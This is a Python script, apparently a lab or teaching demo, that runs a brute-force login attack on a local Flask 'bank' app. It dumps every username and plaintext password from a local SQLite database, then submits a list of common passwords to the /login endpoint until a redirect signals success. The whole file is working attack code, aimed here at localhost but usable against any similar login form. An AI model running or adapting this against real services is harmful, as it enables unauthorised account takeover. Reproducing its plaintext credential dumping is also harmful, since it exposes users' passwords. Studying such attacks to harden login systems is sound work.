import sqlite3
import requests
import time
import sys

def main():
    print("\n" + "="*60)
    print("   🔐 DATABASE BRUTE FORCE ATTACK")
    print("="*60)
    
    # Check server
    try:
        requests.get("http://127.0.0.1:5000", timeout=3)
        print("[✓] Server is ONLINE")
    except:
        print("[✗] ERROR: Server is OFFLINE!")
        print("    Make sure Flask is running: python app.py")
        input("\nPress Enter to exit...")
        return
    
    # Connect to database
    try:
        conn = sqlite3.connect('bank.db')
        cursor = conn.cursor()
        cursor.execute("SELECT id, username, password FROM users")
        db_users = cursor.fetchall()
        conn.close()
        
        print(f"[✓] Found {len(db_users)} users in database")
        print("\n" + "-"*40)
        print("DATABASE CONTENTS:")
        for user in db_users:
            print(f"   {user[1]} : {user[2]}")
        print("-"*40 + "\n")
        
    except Exception as e:
        print(f"[✗] Database error: {e}")
        input("\nPress Enter to exit...")
        return
    
    # Get target
    target = input("[?] Enter username to attack (alice/bob/charlie): ").strip()
    if not target:
        target = "alice"
    
    # Find correct password from database
    correct_password = None
    for user in db_users:
        if user[1] == target:
            correct_password = user[2]
            break
    
    if correct_password:
        print(f"\n[✓] Database shows password for {target} is: {correct_password}")
    else:
        print(f"\n[✗] User {target} not found in database")
        input("\nPress Enter to exit...")
        return
    
    # Password list to try
    passwords = [
        "123456", "password", "12345678", "qwerty", "abc123",
        "111111", "iloveyou", "admin", "welcome", "monkey",
        "login", "password123", "admin123", "qwerty123",
        "1q2w3e4r", "123123", "654321",
        target, f"{target}123", f"{target}@123",
        "alice123", "bob123", "charlie123", "alice", "bob", "charlie"
    ]
    
    print(f"\n[✓] Testing {len(passwords)} passwords")
    print("-"*40)
    print("ATTACKING...\n")
    
    found = False
    attempt = 0
    
    for pwd in passwords:
        attempt += 1
        print(f"[{attempt}] Trying: {pwd}")
        
        try:
            response = requests.post(
                "http://127.0.0.1:5000/login",
                data={"username": target, "password": pwd},
                allow_redirects=False,
                timeout=3
            )
            
            if response.status_code == 302:
                print("\n" + "="*50)
                print(f"✅✅✅ CRACKED! ✅✅✅")
                print("="*50)
                print(f"\n📋 Username: {target}")
                print(f"🔑 Password: {pwd}")
                print(f"🔢 Attempts: {attempt}")
                
                if pwd == correct_password:
                    print(f"\n✅ Matches database password!")
                else:
                    print(f"\n⚠️ WARNING: Database says '{correct_password}' but login accepted '{pwd}'")
                    print("   Your Flask app login may be broken!")
                
                found = True
                break
                
        except Exception as e:
            print(f"   Error: {e}")
            break
    
    if not found:
        print("\n" + "="*50)
        print("❌ FAILED: Password not found")
        print("="*50)
        print(f"\nDatabase password is: {correct_password}")
        print("Try adding this password to the list if not present")
    
    print("\n" + "="*60)
    input("Press Enter to exit...")

if __name__ == "__main__":
    main()